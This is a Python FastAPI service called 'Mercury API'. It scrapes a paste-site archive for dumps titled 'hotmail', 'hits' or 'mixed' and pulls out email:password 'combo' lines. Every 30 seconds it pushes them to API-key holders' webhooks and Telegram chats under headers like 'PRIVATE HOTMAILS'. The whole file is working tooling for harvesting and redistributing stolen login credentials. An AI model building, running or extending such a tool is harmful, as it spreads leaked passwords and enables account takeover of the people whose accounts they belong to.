"""
MERCURY API
FastAPI server for pasteview.com scraping.
Deploy on Railway separately from the bot.
"""

import asyncio
import json
import logging
import os
import re
import secrets
import sqlite3
import time
from contextlib import asynccontextmanager
from datetime import datetime, timezone
from typing import Optional

import aiohttp
from fastapi import FastAPI, Header, HTTPException, BackgroundTasks
from fastapi.middleware.cors import CORSMiddleware
from pydantic import BaseModel
from playwright.async_api import async_playwright

# ─── CONFIG ──────────────────────────────────────────────────────────────────
ARCHIVE_URL      = "https://pasteview.com/paste-archive"
KEYWORDS         = ["hotmail", "hits", "mixed"]
BLACKLIST        = ["omegle", "teens", "bro", "sis", "sister", "brother", "incest", "minor", "underage"]
PAGES_TO_SCAN    = 5
PUSH_INTERVAL    = 30   # seconds between auto-push cycles
ADMIN_KEY        = os.environ["ADMIN_KEY"]  # your secret key to manage API keys
DB_FILE          = "mercury.db"

# ─── LOGGING ─────────────────────────────────────────────────────────────────
logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(message)s",
    datefmt="%H:%M:%S",
)
log = logging.getLogger("mercury-api")

# ─── DATABASE ────────────────────────────────────────────────────────────────
def get_db():
    conn = sqlite3.connect(DB_FILE)
    conn.row_factory = sqlite3.Row
    return conn

def init_db():
    conn = get_db()
    conn.executescript("""
        CREATE TABLE IF NOT EXISTS api_keys (
            key         TEXT PRIMARY KEY,
            label       TEXT,
            active      INTEGER DEFAULT 1,
            created_at  TEXT,
            last_used   TEXT
        );
        CREATE TABLE IF NOT EXISTS webhooks (
            id          INTEGER PRIMARY KEY AUTOINCREMENT,
            api_key     TEXT,
            url         TEXT,
            keywords    TEXT,
            pages       INTEGER DEFAULT 5,
            active      INTEGER DEFAULT 1,
            created_at  TEXT,
            FOREIGN KEY (api_key) REFERENCES api_keys(key)
        );
        CREATE TABLE IF NOT EXISTS telegram_configs (
            api_key       TEXT PRIMARY KEY,
            bot_token     TEXT,
            chat_id       TEXT,
            header_title  TEXT DEFAULT 'PRIVATE HOTMAILS',
            header_links  TEXT DEFAULT '[]',
            created_at    TEXT,
            FOREIGN KEY (api_key) REFERENCES api_keys(key)
        );
        CREATE TABLE IF NOT EXISTS seen_urls (
            url         TEXT PRIMARY KEY
        );
    """)
    conn.commit()
    conn.close()
    log.info("Database initialized")

def is_valid_key(key: str) -> bool:
    conn = get_db()
    row  = conn.execute("SELECT active FROM api_keys WHERE key = ?", (key,)).fetchone()
    conn.close()
    if row and row["active"]:
        conn = get_db()
        conn.execute("UPDATE api_keys SET last_used = ? WHERE key = ?",
                     (datetime.now(timezone.utc).isoformat(), key))
        conn.commit()
        conn.close()
        return True
    return False

def get_seen_urls() -> set:
    conn  = get_db()
    rows  = conn.execute("SELECT url FROM seen_urls").fetchall()
    conn.close()
    return {r["url"] for r in rows}

def add_seen_urls(urls: list[str]):
    conn = get_db()
    conn.executemany("INSERT OR IGNORE INTO seen_urls (url) VALUES (?)", [(u,) for u in urls])
    conn.commit()
    conn.close()

# ─── CREDENTIAL VALIDATION ───────────────────────────────────────────────────
EMOJI_RE = re.compile(
    "["
    u"\U0001F600-\U0001F64F"
    u"\U0001F300-\U0001F5FF"
    u"\U0001F680-\U0001F9FF"
    u"\U00002600-\U000027BF"
    u"\U0001FA00-\U0001FA6F"
    u"\U0001FA70-\U0001FAFF"
    u"\U00002702-\U000027B0"
    "]+", flags=re.UNICODE
)
JUNK_DOMAINS   = ("t.me", "telegram.me", "discord.gg", "http://", "https://")
VALID_EMAIL_RE = re.compile(r"^[a-zA-Z0-9._%+\-]+@[a-zA-Z0-9.\-]+\.[a-zA-Z]{2,}$")

def is_valid_combo(line: str) -> bool:
    if not line or len(line) > 200 or "|" in line:
        return False
    if EMOJI_RE.search(line) or any(d in line.lower() for d in JUNK_DOMAINS):
        return False
    if ":" not in line:
        return False
    parts = line.split(":", 1)
    email, password = parts[0].strip(), parts[1].strip()
    if not password or len(password) < 3:
        return False
    return bool(VALID_EMAIL_RE.match(email))

def extract_credentials(raw: str) -> list[str]:
    seen, lines = set(), []
    for line in raw.splitlines():
        line = line.strip()
        if line and is_valid_combo(line) and line not in seen:
            seen.add(line)
            lines.append(line)
    return lines

# ─── SCRAPER ─────────────────────────────────────────────────────────────────
async def scrape_archive(keywords: list[str] = KEYWORDS, pages: int = PAGES_TO_SCAN) -> list[dict]:
    found = []
    async with async_playwright() as p:
        browser = await p.chromium.launch(
            headless=True,
            args=["--no-sandbox", "--disable-setuid-sandbox", "--disable-dev-shm-usage"]
        )
        page = await browser.new_page()
        try:
            await page.goto(ARCHIVE_URL, wait_until="networkidle", timeout=30000)
            await page.wait_for_timeout(2000)

            for page_num in range(1, pages + 1):
                if page_num > 1:
                    navigated = False
                    buttons   = await page.query_selector_all("button")
                    for btn in buttons:
                        text = await btn.text_content()
                        if text and text.strip().lower() in ["next", ">", "»", "→", "▶"]:
                            disabled = await btn.get_attribute("disabled")
                            aria_dis = await btn.get_attribute("aria-disabled")
                            if disabled is not None or aria_dis == "true":
                                break
                            await btn.click()
                            await page.wait_for_timeout(2000)
                            navigated = True
                            break
                    if not navigated:
                        break

                matches = await page.evaluate("""
                    (keywords) => {
                        const results = [];
                        for (const a of document.querySelectorAll('a')) {
                            const text = (a.innerText || a.textContent || '').toLowerCase();
                            if (keywords.some(k => text.includes(k))) {
                                const href = a.href;
                                if (href
                                    && !href.includes('/paste-archive')
                                    && !href.includes('/new')
                                    && !href.endsWith('/')
                                    && href !== window.location.href) {
                                    results.push({
                                        title: (a.innerText || a.textContent || '').trim().replace(/\\s+/g, ' '),
                                        url: href
                                    });
                                }
                            }
                        }
                        return results;
                    }
                """, keywords)
                found.extend(matches)

        except Exception as e:
            log.error(f"Scrape error: {e}")
        finally:
            await browser.close()

    seen_set = set()
    unique   = []
    for item in found:
        if item["url"] in seen_set:
            continue
        if any(b in item["title"].lower() for b in BLACKLIST):
            continue
        seen_set.add(item["url"])
        unique.append(item)
    return unique


async def extract_paste_content(url: str) -> list[str]:
    async with async_playwright() as p:
        browser = await p.chromium.launch(
            headless=True,
            args=["--no-sandbox", "--disable-setuid-sandbox", "--disable-dev-shm-usage"]
        )
        page = await browser.new_page()
        try:
            await page.goto(url, wait_until="networkidle", timeout=15000)
            await page.wait_for_timeout(1500)

            raw = await page.evaluate("""
                () => {
                    if (window.ace) {
                        const editors = document.querySelectorAll('.ace_editor');
                        for (let ed of editors) {
                            try { const v = ace.edit(ed).getValue(); if (v && v.trim()) return v; } catch(e) {}
                        }
                    }
                    return null;
                }
            """)

            if not raw or not raw.strip():
                await page.evaluate("() => { const s = document.querySelector('.ace_scroller'); if (s) s.scrollTop = s.scrollHeight; }")
                await page.wait_for_timeout(800)
                lines = await page.query_selector_all("div.ace_line")
                raw   = "\n".join([(await l.text_content() or "").strip() for l in lines])

            if not raw or not raw.strip():
                pre = await page.query_selector("pre")
                if pre:
                    raw = await pre.text_content()

            return extract_credentials(raw or "")

        except Exception as e:
            log.error(f"Content extract error for {url}: {e}")
            return []
        finally:
            await browser.close()

# ─── AUTO-PUSH BACKGROUND TASK ────────────────────────────────────────────────
push_lock = asyncio.Lock()

async def auto_push_loop():
    while True:
        await asyncio.sleep(PUSH_INTERVAL)
        if push_lock.locked():
            continue
        async with push_lock:
            try:
                conn     = get_db()
                webhooks = conn.execute(
                    "SELECT * FROM webhooks WHERE active = 1"
                ).fetchall()
                conn.close()

                if not webhooks:
                    continue

                seen_urls = get_seen_urls()
                pastes    = await scrape_archive()
                new_pastes = [p for p in pastes if p["url"] not in seen_urls]

                if not new_pastes:
                    continue

                add_seen_urls([p["url"] for p in new_pastes])
                log.info(f"Auto-push: {len(new_pastes)} new paste(s)")

                # Extract content for new pastes
                results = []
                for paste in new_pastes[:5]:
                    creds = await extract_paste_content(paste["url"])
                    results.append({
                        "title":  paste["title"],
                        "url":    paste["url"],
                        "combos": creds,
                        "count":  len(creds)
                    })

                # Push to each registered webhook
                async with aiohttp.ClientSession() as session:
                    for wh in webhooks:
                        wh_keywords = json.loads(wh["keywords"]) if wh["keywords"] else KEYWORDS
                        filtered    = [r for r in results if any(k in r["title"].lower() for k in wh_keywords)]
                        if not filtered:
                            continue
                        payload = {
                            "timestamp": datetime.now(timezone.utc).isoformat(),
                            "pastes":    filtered,
                            "total_combos": sum(r["count"] for r in filtered)
                        }
                        # Push to webhook URL if set
                        if wh["url"]:
                            try:
                                await session.post(wh["url"], json=payload, timeout=aiohttp.ClientTimeout(total=10))
                                log.info(f"Pushed to webhook {wh['url']}")
                            except Exception as e:
                                log.error(f"Webhook push failed for {wh['url']}: {e}")

                        # Push to Telegram if configured
                        conn   = get_db()
                        tg_row = conn.execute("SELECT * FROM telegram_configs WHERE api_key = ?", (wh["api_key"],)).fetchone()
                        conn.close()
                        if tg_row:
                            all_combos = [c for r in filtered for c in r["combos"]]
                            if all_combos:
                                ts     = datetime.now(timezone.utc).strftime("%Y%m%d_%H%M%S")
                                titles = " ".join(r["title"].lower() for r in filtered)
                                if "hotmail" in titles:
                                    label = "hotmail"
                                elif "hits" in titles:
                                    label = "hits"
                                elif "mix" in titles or "mixed" in titles:
                                    label = "mix"
                                else:
                                    label = "content"
                                filename = f"{label}_{ts}.txt"

                                # Build custom header
                                header_title = tg_row["header_title"] or "PRIVATE HOTMAILS"
                                header_links = json.loads(tg_row["header_links"] or "[]")
                                tg_header    = f"{header_title.upper()} {label.upper()}\n"
                                tg_header   += "------------------------\n"
                                for link in header_links:
                                    tg_header += f"{link}\n"
                                if header_links:
                                    tg_header += "\n"

                                import random
                                random.shuffle(all_combos)
                                await send_to_telegram(
                                    tg_row["bot_token"],
                                    tg_row["chat_id"],
                                    tg_header + "\n".join(all_combos),
                                    filename
                                )

            except Exception as e:
                log.error(f"Auto-push loop error: {e}")

# ─── APP STARTUP ─────────────────────────────────────────────────────────────
@asynccontextmanager
async def lifespan(app: FastAPI):
    init_db()
    asyncio.create_task(auto_push_loop())
    log.info("Mercury API started")
    yield

app = FastAPI(title="Mercury API", description="Pasteview scraper API", lifespan=lifespan)
app.add_middleware(CORSMiddleware, allow_origins=["*"], allow_methods=["*"], allow_headers=["*"])

# ─── AUTH HELPER ─────────────────────────────────────────────────────────────
def require_key(x_api_key: str = Header(...)):
    if not is_valid_key(x_api_key):
        raise HTTPException(status_code=401, detail="Invalid or inactive API key")
    return x_api_key

def require_admin(x_api_key: str = Header(...)):
    if x_api_key != ADMIN_KEY:
        raise HTTPException(status_code=403, detail="Admin access required")
    return x_api_key

# ─── MODELS ──────────────────────────────────────────────────────────────────
class ScrapeRequest(BaseModel):
    keywords: Optional[list[str]] = KEYWORDS
    pages:    Optional[int]       = 3
    extract:  Optional[bool]      = False  # if True, also extract combos

class WebhookRequest(BaseModel):
    url:      str
    keywords: Optional[list[str]] = KEYWORDS
    pages:    Optional[int]       = 5

class CreateKeyRequest(BaseModel):
    label: str

class TelegramConfig(BaseModel):
    bot_token:   str
    chat_id:     str
    header_title: Optional[str] = "PRIVATE HOTMAILS"   # e.g. "WAR CLOUD PRIVATE HOTMAILS"
    header_links: Optional[list[str]] = []              # list of links shown below the title

async def send_to_telegram(bot_token: str, chat_id: str, text: str, filename: str):
    """Send a .txt file to a Telegram chat."""
    url  = f"https://api.telegram.org/bot{bot_token}/sendDocument"
    data = aiohttp.FormData()
    data.add_field("chat_id", chat_id)
    data.add_field("document", text.encode(), filename=filename, content_type="text/plain")
    try:
        async with aiohttp.ClientSession() as session:
            async with session.post(url, data=data) as resp:
                if resp.status != 200:
                    body = await resp.text()
                    log.error(f"Telegram push error {resp.status}: {body}")
                else:
                    log.info(f"Pushed to Telegram [{chat_id}]")
    except Exception as e:
        log.error(f"Failed to push to Telegram: {e}")


# ─── ROUTES ──────────────────────────────────────────────────────────────────

@app.get("/")
async def root():
    return {
        "name":    "Mercury API",
        "version": "1.0.0",
        "docs":    "/docs"
    }


@app.get("/status")
async def status():
    """Check if Pasteview is reachable."""
    try:
        async with aiohttp.ClientSession() as session:
            async with session.get(ARCHIVE_URL, timeout=aiohttp.ClientTimeout(total=8)) as resp:
                up = resp.status == 200
    except Exception:
        up = False
    return {
        "pasteview_online": up,
        "timestamp": datetime.now(timezone.utc).isoformat()
    }


@app.post("/scrape")
async def scrape(body: ScrapeRequest, x_api_key: str = Header(...)):
    """Manually trigger a scrape. Returns found pastes and optionally their combos."""
    require_key(x_api_key)

    pages    = min(body.pages or 3, 5)
    keywords = body.keywords or KEYWORDS

    try:
        pastes = await scrape_archive(keywords=keywords, pages=pages)
    except Exception as e:
        raise HTTPException(status_code=500, detail=f"Scrape failed: {e}")

    results = []
    for paste in pastes:
        entry = {"title": paste["title"], "url": paste["url"]}
        if body.extract:
            entry["combos"] = await extract_paste_content(paste["url"])
            entry["count"]  = len(entry["combos"])
        results.append(entry)

    return {
        "found":     len(results),
        "keywords":  keywords,
        "pages":     pages,
        "timestamp": datetime.now(timezone.utc).isoformat(),
        "pastes":    results
    }


@app.post("/webhook/register")
async def register_webhook(body: WebhookRequest, x_api_key: str = Header(...)):
    """Register a webhook URL to receive auto-pushed results."""
    require_key(x_api_key)

    conn = get_db()
    # Remove any existing webhook for this key
    conn.execute("DELETE FROM webhooks WHERE api_key = ?", (x_api_key,))
    conn.execute(
        "INSERT INTO webhooks (api_key, url, keywords, pages, created_at) VALUES (?, ?, ?, ?, ?)",
        (x_api_key, body.url, json.dumps(body.keywords), min(body.pages, 5),
         datetime.now(timezone.utc).isoformat())
    )
    conn.commit()
    conn.close()
    return {"message": "Webhook registered", "url": body.url}


@app.delete("/webhook")
async def delete_webhook(x_api_key: str = Header(...)):
    """Remove your registered webhook."""
    require_key(x_api_key)
    conn = get_db()
    conn.execute("DELETE FROM webhooks WHERE api_key = ?", (x_api_key,))
    conn.commit()
    conn.close()
    return {"message": "Webhook removed"}


@app.get("/webhook")
async def get_webhook(x_api_key: str = Header(...)):
    """Get your current registered webhook."""
    require_key(x_api_key)
    conn = get_db()
    row  = conn.execute("SELECT * FROM webhooks WHERE api_key = ?", (x_api_key,)).fetchone()
    conn.close()
    if not row:
        return {"webhook": None}
    return {"webhook": {"url": row["url"], "keywords": json.loads(row["keywords"]), "pages": row["pages"]}}


@app.post("/telegram/register")
async def register_telegram(body: TelegramConfig, x_api_key: str = Header(...)):
    """Register a Telegram bot token and chat ID to receive auto-push results."""
    require_key(x_api_key)
    conn = get_db()
    conn.execute(
        "INSERT OR REPLACE INTO telegram_configs (api_key, bot_token, chat_id, header_title, header_links, created_at) VALUES (?, ?, ?, ?, ?, ?)",
        (x_api_key, body.bot_token, body.chat_id, body.header_title,
         json.dumps(body.header_links), datetime.now(timezone.utc).isoformat())
    )
    conn.commit()
    conn.close()
    return {"message": "Telegram configured", "chat_id": body.chat_id}


@app.delete("/telegram")
async def delete_telegram(x_api_key: str = Header(...)):
    """Remove your Telegram configuration."""
    require_key(x_api_key)
    conn = get_db()
    conn.execute("DELETE FROM telegram_configs WHERE api_key = ?", (x_api_key,))
    conn.commit()
    conn.close()
    return {"message": "Telegram config removed"}


@app.get("/telegram")
async def get_telegram(x_api_key: str = Header(...)):
    """Get your current Telegram configuration."""
    require_key(x_api_key)
    conn = get_db()
    row  = conn.execute("SELECT chat_id, created_at FROM telegram_configs WHERE api_key = ?", (x_api_key,)).fetchone()
    conn.close()
    if not row:
        return {"telegram": None}
    return {"telegram": {
        "chat_id":      row["chat_id"],
        "header_title": row["header_title"],
        "header_links": json.loads(row["header_links"] or "[]"),
        "created_at":   row["created_at"]
    }}


# ─── ADMIN ROUTES ─────────────────────────────────────────────────────────────

@app.post("/admin/keys/create")
async def create_key(body: CreateKeyRequest, x_api_key: str = Header(...)):
    """Create a new API key."""
    require_admin(x_api_key)
    new_key = secrets.token_urlsafe(32)
    conn    = get_db()
    conn.execute(
        "INSERT INTO api_keys (key, label, created_at) VALUES (?, ?, ?)",
        (new_key, body.label, datetime.now(timezone.utc).isoformat())
    )
    conn.commit()
    conn.close()
    return {"key": new_key, "label": body.label}


@app.delete("/admin/keys/{key}")
async def revoke_key(key: str, x_api_key: str = Header(...)):
    """Revoke an API key."""
    require_admin(x_api_key)
    conn = get_db()
    conn.execute("UPDATE api_keys SET active = 0 WHERE key = ?", (key,))
    conn.commit()
    conn.close()
    return {"message": f"Key {key} revoked"}


@app.get("/admin/keys")
async def list_keys(x_api_key: str = Header(...)):
    """List all API keys."""
    require_admin(x_api_key)
    conn = get_db()
    rows = conn.execute("SELECT key, label, active, created_at, last_used FROM api_keys").fetchall()
    conn.close()
    return {"keys": [dict(r) for r in rows]}


@app.get("/admin/webhooks")
async def list_webhooks(x_api_key: str = Header(...)):
    """List all registered webhooks."""
    require_admin(x_api_key)
    conn = get_db()
    rows = conn.execute("SELECT * FROM webhooks").fetchall()
    conn.close()
    return {"webhooks": [dict(r) for r in rows]}